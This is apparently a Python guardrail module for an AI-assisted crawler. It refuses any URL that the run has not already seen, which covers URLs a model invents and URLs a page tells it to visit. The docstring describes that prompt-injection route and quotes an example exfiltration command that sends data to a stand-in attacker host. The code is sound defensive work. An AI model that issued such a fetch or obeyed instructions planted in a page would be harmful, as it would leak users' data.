"""Guardrails for what the crawler fetches, reads and passes to a model (spec 003 R14).

Everything here is deterministic and offline. The layers, from the model outward:

1. **URL provenance** (``SeenUrls``, ``refuse_url``): a tool fetches only a URL this run
   has already seen in a search hit, a sampled page's links, a terms link or a redirect
   target. A URL the model invents, or one a page told it to visit, is refused before
   any request leaves the machine, which also closes the exfiltration channel of
   "fetch https://attacker/?q=<data>".

The module grows one layer per guardrail; ``docs/security.md`` is the threat model.
"""

from __future__ import annotations

from urllib.parse import urlsplit

from crawler.contracts import ToolError, ToolErrorCode, normalise_url

MAX_URL_CHARS = 2048
# A page can link to thousands of URLs; the run only needs the first ones it might use.
MAX_LINKS_PER_PAGE = 200
MAX_SEEN = 20_000


def url_shape_error(url: str) -> str | None:
    """Why ``url`` is not a URL the crawler would ever fetch, or ``None`` if it is."""
    if len(url) > MAX_URL_CHARS:
        return "too_long"
    try:
        parts = urlsplit(url.strip())
        host = parts.hostname
    except ValueError:
        return "malformed"
    if parts.scheme not in ("http", "https") or not host:
        return "bad_scheme"
    if parts.username is not None or parts.password is not None:
        return "userinfo"
    return None


def _host_key(host: str) -> str:
    host = host.lower().rstrip(".")
    return host.removeprefix("www.")


class SeenUrls:
    """The URLs, and hosts, this run may fetch because it has seen them.

    ``strict`` is off only in tests that exercise a tool without a search before it.
    """

    def __init__(self, *, strict: bool = True) -> None:
        self.strict = strict
        self._urls: set[str] = set()
        self._hosts: set[str] = set()

    def add(self, url: str) -> None:
        if len(self._urls) >= MAX_SEEN or url_shape_error(url) is not None:
            return
        self._urls.add(normalise_url(url))
        self._hosts.add(_host_key(urlsplit(url).hostname or ""))

    def add_links(self, urls: list[str]) -> None:
        for url in urls[:MAX_LINKS_PER_PAGE]:
            self.add(url)

    def knows(self, url: str) -> bool:
        return not self.strict or normalise_url(url) in self._urls

    def knows_host(self, domain: str) -> bool:
        return not self.strict or _host_key(domain) in self._hosts

    def __len__(self) -> int:
        return len(self._urls)


def refuse_url(url: str, seen: SeenUrls) -> ToolError | None:
    """A ``ToolError`` for a URL the run must not fetch, or ``None`` to go ahead."""
    if url_shape_error(url) is not None:
        return ToolError(error=ToolErrorCode.BAD_INPUT, retryable=False)
    if not seen.knows(url):
        return ToolError(error=ToolErrorCode.URL_NOT_FROM_RESULTS, retryable=False)
    return None


def refuse_domain(domain: str, seen: SeenUrls) -> ToolError | None:
    if not seen.knows_host(domain):
        return ToolError(error=ToolErrorCode.URL_NOT_FROM_RESULTS, retryable=False)
    return None
